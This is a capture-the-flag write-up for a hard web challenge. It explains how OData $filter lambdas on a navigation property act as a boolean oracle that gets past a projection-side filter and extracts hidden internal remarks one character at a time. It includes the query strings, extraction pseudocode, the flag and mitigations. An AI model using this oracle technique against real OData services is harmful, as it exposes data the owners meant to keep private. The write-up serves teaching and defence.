# Avis de mauvais temps — Write-up

## Flag

`DCI{m3730c4pr1c13u53m4150nc0n71nu3_29caf019446e}`

## Category & difficulty

Web · hard · OData injection (closest OWASP API1 analogue — Broken Object Property Level Authorization, but on the query side rather than the projection side).

## Reconnaissance

The site `https://avis-de-mauvais-temps.<domain>` shows a bilingual schedule of indoor activities with a "bad weather notice" banner. The footer drops a discreet detail:

> Schedule system powered by **Camp O'Data v4.2** — the best summer-camp management system since 2020.

The product name ("O'Data") is the wink. The network inspector (DevTools → Network) quickly confirms it really is an OData API:

```
GET /odata/Activities?$select=id,day,time,name,location,capacity,isCancelled&$top=200
```

Response:

```json
{
  "@odata.context": "$metadata#Activities",
  "value": [ {"id": 1, "day": "Lundi", ...}, ... ]
}
```

The `$metadata` prefix is the canonical OData hint. We query it directly.

## $metadata — discovering the schema

```
GET /odata/$metadata
```

Returns an EDM XML that declares **two** entity types:

- `Activity` (id, day, time, name, location, capacity, isCancelled)
- `Remark` (id, activityId, author, content, **isInternal**)

And a navigation `Activity → RelatedRemarks: Collection(Remark)`.

The frontend never displayed any remarks. More importantly, the `isInternal` property hints that a subset of remarks are **non-public** — nothing on the public page gave that away, only the OData schema betrays their existence. And once we look at the public remarks (via `$expand`, right below), remark #1 on the "Atelier d'écriture" activity confirms the lead:

> "See the staff's internal remarks for the list of materials at risk."

## Direct attempt — the Remarks entity set is locked

```
GET /odata/Remarks  →  403 Forbidden
```

The entity set is protected. But `$metadata` confirms that `Activity.RelatedRemarks` is still exposed.

## $expand — first wall

```
GET /odata/Activities?$expand=RelatedRemarks
```

Returns each activity with at most one harmless public remark. No trace of an internal remark. Apparently locked down… **except** `$expand` is filtered on the projection side (a response interceptor strips remarks with `isInternal=true` before serialization). It is *that* control which is buggy.

## $filter with lambdas — the bypass

OData lambdas (`any()`, `all()`) are evaluated **inside the filter engine**, upstream of the projection interceptor. The filter therefore sees *every* remark, including the internal ones. We can use it as a boolean oracle:

```
GET /odata/Activities?$filter=RelatedRemarks/any(r: startswith(r/content, 'DCI%7B'))
                    &$select=id,name&$top=1
```

→ Returns activity #2 (`Cinéma — courts métrages québécois`). This confirms that at least one internal remark starts with `DCI{`.

With a wrong prefix (`DCI{z`), the list is empty. A clean binary oracle.

## Character-by-character extraction

```
function probe(prefix):
    return GET /odata/Activities?$filter=RelatedRemarks/any(r: startswith(r/content, '<prefix>'))
                                &$select=id&$top=1
           .value.length > 0

flag = "DCI{"
while not flag.endswith('}'):
    for c in alphabet:
        if probe(flag + c):
            flag += c
            break
return flag
```

Useful alphabet: lowercase, uppercase, digits, `_`, `-`, `{`, `}`, plus a few punctuation marks. Remember to URL-encode `{` → `%7B` and `}` → `%7D` (the OData parser rejects unencoded literals).

An automated solver runs in **under a second** against the service. See [`solve.js`](solve.js) for the full implementation:

```
node solve.js https://avis-de-mauvais-temps.<domain>
→ DCI{m3730c4pr1c13u53m4150nc0n71nu3_29caf019446e}
```

## Why this bug is plausible

This is the OData/REST counterpart of a classic GraphQL mistake: sanitization happens at serialization time (stripping `isInternal=true` fields) while filters operate upstream on the raw data. The developer locked down the direct `EntitySet` (`/Remarks` → 403) and masks internal remarks during expansion — but forgot that `$filter` can traverse the navigation and apply arbitrary predicates to it.

## Mitigations

1. Apply the same authz policy at the **query layer**, not only at the projection layer: filter the `Remarks` set according to the caller's context before `$filter` ever sees it.
2. Reject lambdas (`any`/`all`) on navigations that point to entities containing sensitive fields.
3. Better still: pull the `content` field of internal remarks out of the same model. Store internal remarks in a separate table, never navigable from the public EDM.
